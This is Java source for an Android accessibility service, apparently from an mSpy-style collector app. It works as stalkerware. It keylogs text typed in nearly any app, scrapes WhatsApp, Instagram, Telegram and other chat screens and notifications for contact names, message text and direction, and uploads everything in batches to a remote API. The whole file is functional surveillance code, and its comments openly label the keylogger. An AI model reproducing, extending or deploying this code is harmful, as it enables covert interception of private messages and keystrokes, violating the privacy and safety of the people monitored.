package com.mspy.collector.services;

import android.accessibilityservice.AccessibilityService;
import android.app.Notification;
import android.graphics.Rect;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.Parcelable;
import android.util.DisplayMetrics;
import android.util.Log;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import android.widget.Toast;
import com.google.gson.JsonArray;
import com.google.gson.JsonObject;
import com.mspy.collector.api.ApiClient;
import java.util.HashSet;
import java.util.List;
import java.util.Set;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.regex.Pattern;

public class AccessibilityCollectorService extends AccessibilityService {
    private static final String TAG = "MSPY";
    private static final Pattern SUMMARY_PATTERN = Pattern.compile(
            "^\\d+\\s+(new\\s+)?(mensagens|messages|conversas|chats).*",
            Pattern.CASE_INSENSITIVE
    );

    private ApiClient apiClient;
    private final ExecutorService executor = Executors.newSingleThreadExecutor();
    private final Handler mainHandler = new Handler(Looper.getMainLooper());
    private static final Set<String> sentMessagesCache = new HashSet<>();

    // Keylogger: buffer de entradas digitadas + cache anti-duplicação
    private static final java.util.List<JsonObject> pendingKeylog = new java.util.ArrayList<>();
    private static final Set<String> keylogCache = new HashSet<>();
    private static final int KEYLOG_FLUSH_THRESHOLD = 10;
    private final Runnable keylogFlushTask = new Runnable() {
        @Override
        public void run() {
            flushKeylog();
            mainHandler.postDelayed(this, 60_000L);
        }
    };

    private void showToast(final String message) {
        mainHandler.post(() -> Toast.makeText(getApplicationContext(), message, Toast.LENGTH_SHORT).show());
    }

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        apiClient = new ApiClient(this);
        mainHandler.postDelayed(keylogFlushTask, 60_000L);
        showToast("♿ Acessibilidade Conectada!");
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null || event.getPackageName() == null) return;

        String pkg = event.getPackageName().toString();

        // 0. Keylogger: texto digitado em qualquer app monitorável por acessibilidade
        if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            captureKeylog(pkg, event);
        }

        if (!isMonitored(pkg)) return;

        // 1. Notificações: prioriza Notification.extras (EXTRA_TITLE / EXTRA_TEXT)
        if (event.getEventType() == AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED) {
            handleNotificationEvent(pkg, event);
            return;
        }

        // 2. Tela de chat ativa: extrai contato real, texto e direção pela posição na tela
        AccessibilityNodeInfo root = getRootInActiveWindow();
        AccessibilityNodeInfo source = event.getSource();
        AccessibilityNodeInfo searchRoot = source != null ? source : root;
        if (searchRoot == null) return;

        String sender = extractActiveChatSender(pkg, root);
        if (isInvalidName(sender)) {
            sender = "Desconhecido";
        }

        String[] messageViewIds = new String[]{
                pkg + ":id/message_text",
                "com.whatsapp:id/message_text",
                "com.whatsapp.w4b:id/message_text",
                "com.instagram.android:id/direct_text_message_text_view"
        };

        DisplayMetrics dm = getResources().getDisplayMetrics();
        int screenMidX = dm.widthPixels / 2;

        for (String viewId : messageViewIds) {
            try {
                List<AccessibilityNodeInfo> messageNodes = searchRoot.findAccessibilityNodeInfosByViewId(viewId);
                if (messageNodes != null && !messageNodes.isEmpty()) {
                    for (AccessibilityNodeInfo node : messageNodes) {
                        if (node != null && node.getText() != null) {
                            String msg = node.getText().toString().trim();
                            if (msg.length() > 1 && !isNoiseText(msg)) {
                                String direction = detectDirection(node, screenMidX);
                                sendAppMessage(pkg, sender, msg, direction);
                            }
                        }
                    }
                    break;
                }
            } catch (Exception ignored) {
            }
        }
    }

    // ---- Keylogger ----

    private boolean isKeylogExcluded(String pkg) {
        if (pkg == null) return true;
        String lower = pkg.toLowerCase();
        return lower.startsWith("com.mspy.collector")
                || lower.contains("inputmethod")
                || lower.contains("keyboard")
                || lower.contains("launcher")
                || lower.contains("systemui");
    }

    private void captureKeylog(String pkg, AccessibilityEvent event) {
        try {
            if (isKeylogExcluded(pkg)) return;

            AccessibilityNodeInfo source = event.getSource();
            if (source != null && source.isPassword()) return;

            if (event.getText() == null || event.getText().isEmpty()) return;
            StringBuilder sb = new StringBuilder();
            for (CharSequence cs : event.getText()) {
                if (cs != null) sb.append(cs);
            }
            String text = sb.toString().trim();
            if (text.length() < 2 || isNoiseText(text)) return;

            String cacheKey = pkg + ":" + text;
            synchronized (keylogCache) {
                if (keylogCache.contains(cacheKey)) return;
                if (keylogCache.size() > 400) keylogCache.clear();
                keylogCache.add(cacheKey);
            }

            JsonObject entry = new JsonObject();
            entry.addProperty("app", pkg);
            entry.addProperty("text", text);
            entry.addProperty("timestamp", System.currentTimeMillis());

            synchronized (pendingKeylog) {
                pendingKeylog.add(entry);
                if (pendingKeylog.size() >= KEYLOG_FLUSH_THRESHOLD) {
                    flushKeylog();
                }
            }        } catch (Exception e) {
            Log.w(TAG, "Erro captura keylog: " + e.getMessage());
        }
    }

    private void flushKeylog() {
        JsonArray batch = new JsonArray();
        synchronized (pendingKeylog) {
            if (pendingKeylog.isEmpty()) return;
            for (JsonObject entry : pendingKeylog) {
                batch.add(entry);
            }
            pendingKeylog.clear();
        }
        JsonObject payload = new JsonObject();
        payload.add("entries", batch);
        Log.d(TAG, "Enviando keylog: " + batch.size() + " entradas");
        executor.execute(() -> {
            boolean sent = apiClient.sendData("/data/keylog", payload);
            if (!sent) {
                Log.w(TAG, "Falha ao enviar lote de keylog (" + batch.size() + " entradas)");
            }
        });
    }

    private void handleNotificationEvent(String pkg, AccessibilityEvent event) {
        String sender = null;
        String messageText = null;

        Parcelable parcelable = event.getParcelableData();
        if (parcelable instanceof Notification) {
            Notification notification = (Notification) parcelable;
            Bundle extras = notification.extras;
            if (extras != null) {
                CharSequence convTitle = extras.getCharSequence(Notification.EXTRA_CONVERSATION_TITLE);
                CharSequence title = extras.getCharSequence(Notification.EXTRA_TITLE);
                CharSequence bigText = extras.getCharSequence(Notification.EXTRA_BIG_TEXT);
                CharSequence text = extras.getCharSequence(Notification.EXTRA_TEXT);

                if (convTitle != null && !convTitle.toString().trim().isEmpty()) {
                    sender = convTitle.toString().trim();
                } else if (title != null && !title.toString().trim().isEmpty()) {
                    sender = title.toString().trim();
                }

                if (bigText != null && !bigText.toString().trim().isEmpty()) {
                    messageText = bigText.toString().trim();
                } else if (text != null && !text.toString().trim().isEmpty()) {
                    messageText = text.toString().trim();
                }
            }
        }

        // Fallback via event.getText() se Notification.extras não trouxe os campos
        if (messageText == null && event.getText() != null && !event.getText().isEmpty()) {
            CharSequence first = event.getText().get(0);
            if (first != null) {
                String raw = first.toString().trim();
                if (raw.contains(":") && sender == null) {
                    int idx = raw.indexOf(':');
                    String possibleSender = raw.substring(0, idx).trim();
                    String possibleBody = raw.substring(idx + 1).trim();
                    if (!possibleSender.isEmpty() && !possibleBody.isEmpty() && !isInvalidName(possibleSender)) {
                        sender = possibleSender;
                        messageText = possibleBody;
                    }
                } else if (!isNoiseText(raw)) {
                    messageText = raw;
                }
            }
        }

        if (messageText == null || isNoiseText(messageText) || SUMMARY_PATTERN.matcher(messageText).matches()) {
            return;
        }
        
        // Filtra notificações de sistema do Instagram/redes sociais
        if (isSystemNotification(messageText)) {
            return;
        }
        
        if (isInvalidName(sender)) {
            sender = "Desconhecido";
        }

        sendAppMessage(pkg, sender, messageText, "incoming");
    }

    private String extractActiveChatSender(String pkg, AccessibilityNodeInfo root) {
        if (root == null) return null;

        String[] titleViewIds = new String[]{
                pkg + ":id/conversation_contact_name",
                "com.whatsapp:id/conversation_contact_name",
                "com.whatsapp.w4b:id/conversation_contact_name",
                "com.instagram.android:id/thread_title",
                "com.instagram.android:id/header_title",
                "org.telegram.messenger:id/action_bar_title",
                "org.telegram.messenger.web:id/action_bar_title"
        };

        for (String viewId : titleViewIds) {
            try {
                List<AccessibilityNodeInfo> nodes = root.findAccessibilityNodeInfosByViewId(viewId);
                if (nodes != null && !nodes.isEmpty()) {
                    for (AccessibilityNodeInfo node : nodes) {
                        if (node != null && node.getText() != null) {
                            String name = node.getText().toString().trim();
                            if (!isInvalidName(name)) {
                                return name;
                            }
                        }
                    }
                }
            } catch (Exception ignored) {
            }
        }
        return null;
    }

    private String detectDirection(AccessibilityNodeInfo node, int screenMidX) {
        try {
            Rect bounds = new Rect();
            node.getBoundsInScreen(bounds);
            if (bounds.width() > 0) {
                int centerX = (bounds.left + bounds.right) / 2;
                return centerX > screenMidX ? "outgoing" : "incoming";
            }
        } catch (Exception ignored) {
        }
        return "incoming";
    }

    private boolean isInvalidName(String name) {
        if (name == null) return true;
        String t = name.trim();
        if (t.isEmpty() || t.length() < 2) return true;
        String lower = t.toLowerCase();
        return lower.equals("whatsapp")
                || lower.equals("whatsapp business")
                || lower.equals("telegram")
                || lower.equals("instagram")
                || lower.equals("messenger")
                || lower.equals("online")
                || lower.equals("desconhecido")
                || lower.equals("unknown")
                || lower.contains("visto por último")
                || lower.contains("digitando")
                || lower.contains("last seen")
                || lower.contains("typing");
    }

    private boolean isNoiseText(String text) {
        if (text == null) return true;
        String t = text.trim();
        if (t.length() < 2) return true;
        String lower = t.toLowerCase();
        return lower.equals("whatsapp")
                || lower.equals("whatsapp business")
                || lower.equals("telegram")
                || lower.equals("instagram")
                || lower.equals("messenger")
                || lower.equals("online")
                || lower.equals("digitando...")
                || lower.equals("verificando mensagens novas");
    }

    private void sendAppMessage(String pkg, String sender, String messageText, String direction) {
        if (messageText == null || messageText.trim().length() < 2) return;

        String cacheKey = direction + ":" + sender + ":" + messageText;
        synchronized (sentMessagesCache) {
            if (sentMessagesCache.contains(cacheKey)) {
                return;
            }
            if (sentMessagesCache.size() > 400) {
                sentMessagesCache.clear();
            }
            sentMessagesCache.add(cacheKey);
        }

        String resolvedApp = appName(pkg);
        JsonObject payload = new JsonObject();
        payload.addProperty("app_name", resolvedApp);
        payload.addProperty("package_name", pkg);
        payload.addProperty("contact_name", sender);
        payload.addProperty("sender", sender);
        payload.addProperty("text_content", messageText);
        payload.addProperty("timestamp", System.currentTimeMillis());
        payload.addProperty("direction", direction);

        Log.d(TAG, "Capturada msg de " + resolvedApp + " (" + sender + ") [" + direction + "]: " + messageText);
        executor.execute(() -> {
            boolean sent = apiClient.sendData("/data/apps", payload);
            if (!sent) {
                showToast("❌ Erro ao Enviar msg de " + resolvedApp);
            }
        });
    }

    private boolean isMonitored(String pkg) {
        if (pkg == null) return false;
        String lower = pkg.toLowerCase();
        return lower.contains("whatsapp") ||
               lower.contains("telegram") ||
               lower.contains("instagram") ||
               lower.contains("messenger") ||
               lower.contains("snapchat") ||
               lower.contains("discord") ||
               lower.contains("viber") ||
               lower.contains("line");
    }

    private String appName(String pkg) {
        if (pkg == null) return "Unknown";
        String lower = pkg.toLowerCase();
        if (lower.contains("whatsapp")) return "WhatsApp";
        if (lower.contains("telegram")) return "Telegram";
        if (lower.contains("instagram")) return "Instagram";
        if (lower.contains("messenger") || lower.contains("facebook.orca")) return "Facebook";
        if (lower.contains("snapchat")) return "Snapchat";
        if (lower.contains("discord")) return "Discord";
        if (lower.contains("viber")) return "Viber";
        if (lower.contains("line")) return "LINE";
        return pkg;
    }

    private boolean isSystemNotification(String text) {
        if (text == null || text.length() < 3) return false;
        String lower = text.toLowerCase();
        
        // Instagram: notificações de ação, não conversas reais
        return lower.contains("enviou um reel")
                || lower.contains("enviou uma publicação")
                || lower.contains("enviou um story")
                || lower.contains("começou a seguir você")
                || lower.contains("aceitou sua solicitação")
                || lower.contains("curtiu sua mensagem")
                || lower.contains("reagiu à sua mensagem")
                || lower.contains("compartilharam instants")
                || lower.matches("^novo[s]? (story|instant)[s]?.*")
                || lower.contains("convidou você para colaborar")
                || lower.contains("marcou você em")
                || lower.contains("comentou")
                || lower.contains("curtiu sua foto")
                || lower.contains("curtiu seu vídeo")
                // WhatsApp: notificações de chamada
                || lower.contains("chamada de voz")
                || lower.contains("chamada de vídeo")
                || lower.contains("videochamada")
                || lower.matches("^\\d+ (chamadas? perdidas?|missed calls?).*");
    }

    @Override
    public void onInterrupt() {}

    @Override
    public void onDestroy() {
        mainHandler.removeCallbacks(keylogFlushTask);
        flushKeylog();
        if (executor != null && !executor.isShutdown()) {
            executor.shutdown();
        }
        super.onDestroy();
    }
}
